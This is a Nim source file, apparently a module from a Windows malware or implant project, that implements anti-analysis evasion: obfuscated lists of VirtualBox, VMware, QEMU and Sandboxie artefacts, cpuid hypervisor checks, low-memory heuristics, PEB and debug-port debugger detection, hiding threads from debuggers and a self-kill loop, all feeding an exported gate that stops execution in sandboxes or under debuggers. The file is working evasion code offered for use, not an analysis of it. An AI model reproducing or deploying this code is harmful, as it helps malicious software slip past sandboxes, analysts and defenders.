import std/strutils

import ../global
import ../general/strings
import ../winapi/handlers
import ../winapi/syscall
import ../winapi/utils

const
  processBasicInformation = 0'u32
  processDebugPort = 7'u32
  processDebugObjectHandle = 0x1E'u32
  processDebugFlags = 0x1F'u32
  threadHideFromDebugger = 0x11'u32
  th32CsSnapProcess = 0x00000002'u32
  cpuidHypervisorBit = 1'u32 shl 31
  vmMemoryThreshold = 2'u64 * 1024 * 1024 * 1024
  pebBeingDebuggedOffset = 2
  pebNtGlobalFlagOffset = 0xBC

type
  MemoryStatusEx = object
    dwLength: uint32
    dwMemoryLoad: uint32
    ullTotalPhys, ullAvailPhys: uint64
    ullTotalPageFile, ullAvailPageFile: uint64
    ullTotalVirtual, ullAvailVirtual: uint64
    ullAvailExtendedVirtual: uint64

  SystemInfo = object
    wProcessorArchitecture: uint16
    wReserved: uint16
    dwPageSize: uint32
    lpMinimumApplicationAddress: pointer
    lpMaximumApplicationAddress: pointer
    dwActiveProcessorMask: uint64
    dwNumberOfProcessors: uint32
    dwProcessorType: uint32
    dwAllocationGranularity: uint32
    wProcessorLevel: uint16
    wProcessorRevision: uint16

  ProcessBasicInformation = object
    exitStatus: culong
    pebBaseAddress: pointer
    affinityMask: uint64
    basePriority: int32
    uniqueProcessId: uint64
    inheritedFromUniqueProcessId: uint64

  ProcessEntry32W = object
    dwSize: uint32
    cntUsage: uint32
    th32ProcessID: uint32
    th32DefaultHeapID: uint64
    th32ModuleID: uint32
    cntThreads: uint32
    th32ParentProcessID: uint32
    pcPriClassBase: int32
    dwFlags: uint32
    szExeFile: array[260, uint16]

  CpuRegs = object
    eax, ebx, ecx, edx: uint32

proc getCpuidLeaf(leaf: cuint; a, b, c, d: ptr cuint): cint {.importc: "__get_cpuid", header: "<cpuid.h>".}

let vmServiceKeys = [
  obf("SYSTEM\\CurrentControlSet\\Services\\VBoxGuest"),
  obf("SYSTEM\\CurrentControlSet\\Services\\VBoxService"),
  obf("SYSTEM\\CurrentControlSet\\Services\\VBoxSF"),
  obf("SYSTEM\\CurrentControlSet\\Services\\vmci"),
  obf("SYSTEM\\CurrentControlSet\\Services\\vmhgfs"),
  obf("SYSTEM\\CurrentControlSet\\Services\\vmmouse"),
  obf("SYSTEM\\CurrentControlSet\\Services\\vmx86"),
  obf("SYSTEM\\CurrentControlSet\\Services\\vmrawdsk"),
  obf("SYSTEM\\CurrentControlSet\\Services\\vmusbmouse"),
  obf("SYSTEM\\CurrentControlSet\\Services\\VMTools"),
  obf("SYSTEM\\CurrentControlSet\\Services\\qemu-ga"),
  obf("SYSTEM\\CurrentControlSet\\Services\\SbieDrv"),
  obf("SYSTEM\\CurrentControlSet\\Services\\SbieSvc"),
  obf("SOFTWARE\\Oracle\\VirtualBox Guest Additions"),
  obf("SOFTWARE\\VMware, Inc.\\VMware Tools"),
]

let vmProcessNames = [
  obf("vmtoolsd.exe"),
  obf("vmwaretray.exe"),
  obf("vmwareuser.exe"),
  obf("vboxtray.exe"),
  obf("vboxservice.exe"),
  obf("vboxclient.exe"),
  obf("qemu-ga.exe"),
  obf("sbiesvc.exe"),
  obf("sandboxiedcomlaunch.exe"),
]

let vmModuleNames = [
  obf("sbiedll.dll"),
  obf("cmdvrt32.dll"),
  obf("vmcheck.dll"),
  obf("vmguestlib.dll"),
  obf("vboxhook.dll"),
]

let vmVendorHints = [
  obf("KVM"),
  obf("VMware"),
  obf("VBox"),
  obf("Xen"),
  obf("QEMU"),
  obf("TCG"),
  obf("Parallels"),
  obf("bhyve"),
  obf("prl"),
]

proc readCpuid(leaf: uint32; regs: var CpuRegs): bool =
  # Reads one cpuid leaf into the register container
  var a, b, c, d: cuint
  if getCpuidLeaf(cuint(leaf), addr a, addr b, addr c, addr d) == 0:
    return false
  regs.eax = uint32(a)
  regs.ebx = uint32(b)
  regs.ecx = uint32(c)
  regs.edx = uint32(d)
  true

proc hypervisorVendor(): string =
  # Reads the hypervisor vendor string from cpuid
  var regs: CpuRegs
  if not readCpuid(0x40000000'u32, regs):
    return ""
  result = newString(12)
  copyMem(addr result[0], addr regs.ebx, 4)
  copyMem(addr result[4], addr regs.ecx, 4)
  copyMem(addr result[8], addr regs.edx, 4)

proc cpuSignalsVm(): bool =
  # Checks cpuid for a hypervisor signature
  var regs: CpuRegs
  if not readCpuid(1'u32, regs):
    return false
  if (regs.ecx and cpuidHypervisorBit) == 0:
    return false
  let vendor = hypervisorVendor()
  if vendor.len == 0:
    return false
  if vendor == obf("Microsoft Hv"):
    # Hyper-V also backs VBS/HVCI on some bare metal hosts
    return false
  for hint in vmVendorHints:
    if vendor.contains(hint):
      return true
  true

proc regKeyExists(subKey: string): bool =
  # Checks whether a registry key exists under HKLM
  var w: array[512, uint16]
  if subKey.len + 1 >= w.len:
    return false
  asciiWide(subKey, w)
  var hKey: pointer = nil
  if regOpenKeyExW(hkeyLocalMachine, addr w[0], 0, keyRead, addr hKey) != errorSuccess:
    return false
  discard regCloseKey(hKey)
  true

proc vmProcessRunning(): bool =
  # Checks whether a known VM or sandbox process is running
  let snap = createToolhelp32Snapshot(th32CsSnapProcess, 0)
  if snap == nil or snap == invalidHandle:
    return false
  defer: discard closeHandle(snap)
  var entry: ProcessEntry32W
  entry.dwSize = uint32(sizeof(ProcessEntry32W))
  if process32FirstW(snap, addr entry) == 0:
    return false
  while true:
    let name = wideToAscii(addr entry.szExeFile[0], culong(sizeof(entry.szExeFile))).toLowerAscii()
    for target in vmProcessNames:
      if name == target:
        return true
    if process32NextW(snap, addr entry) == 0:
      break
  false

proc vmModuleLoaded(): bool =
  # Checks whether a known VM or sandbox module is loaded
  for modName in vmModuleNames:
    if getModuleHandleA(modName) != nil:
      return true
  false

proc lowResourceHost(): bool =
  # Flags hosts with the minimal CPU and memory typical of sandboxes
  var si: SystemInfo
  getNativeSystemInfo(addr si)
  if si.dwNumberOfProcessors > 0 and si.dwNumberOfProcessors < 2:
    return true
  var mem: MemoryStatusEx
  mem.dwLength = uint32(sizeof(MemoryStatusEx))
  if globalMemoryStatusEx(addr mem) != 0 and mem.ullTotalPhys > 0 and
      mem.ullTotalPhys < vmMemoryThreshold:
    return true
  false

proc vmDetected(): bool =
  # Runs the anti-VM and anti-sandbox checks
  if cpuSignalsVm():
    return true
  for key in vmServiceKeys:
    if regKeyExists(key):
      return true
  if vmProcessRunning():
    return true
  if vmModuleLoaded():
    return true
  if lowResourceHost():
    return true
  false

proc pebDebugged(): bool =
  # Reads the PEB debug flags through ProcessBasicInformation
  var pbi: ProcessBasicInformation
  var retLen: culong = 0
  if queryInformationProcess(currentProcess, culong(processBasicInformation), addr pbi,
      culong(sizeof(pbi)), addr retLen) != 0:
    return false
  let peb = pbi.pebBaseAddress
  if peb == nil:
    return false
  if cast[ptr byte](cast[int](peb) + pebBeingDebuggedOffset)[] != 0:
    return true
  let flags = cast[ptr uint32](cast[int](peb) + pebNtGlobalFlagOffset)[]
  (flags and 0x70'u32) != 0

proc debugPortSet(): bool =
  # Queries the debug port, debug object handle, and debug flags
  var port: culong = 0
  if queryInformationProcess(currentProcess, culong(processDebugPort), addr port,
      culong(sizeof(port)), nil) == 0 and port != 0:
    return true
  var flags: culong = 1
  if queryInformationProcess(currentProcess, culong(processDebugFlags), addr flags,
      culong(sizeof(flags)), nil) == 0 and flags == 0:
    return true
  var objHandle: pointer = nil
  if queryInformationProcess(currentProcess, culong(processDebugObjectHandle), addr objHandle,
      culong(sizeof(objHandle)), nil) == 0 and objHandle != nil:
    return true
  false

proc hideThreadFromDebugger() =
  # Marks the current thread as hidden from debuggers
  let hThread = getCurrentThread()
  if hThread != nil:
    discard setInformationThread(hThread, culong(threadHideFromDebugger), nil, 0)

proc debuggerDetected(): bool =
  # Runs the anti-debug checks
  if pebDebugged():
    return true
  if debugPortSet():
    return true
  false

proc haltImmediately*(): void =
  # Keeps terminating the process until the kernel ends it
  while true:
    discard terminateProcess(currentProcess, 0)
    sleepMs(1000)

proc antiAnalysisGate*(): bool =
  # Returns false when the host looks like a debugger or a sandbox
  if antiDebug != obf("off"):
    hideThreadFromDebugger()
    if debuggerDetected():
      return false
  if antiVm != obf("off"):
    if vmDetected():
      return false
  true
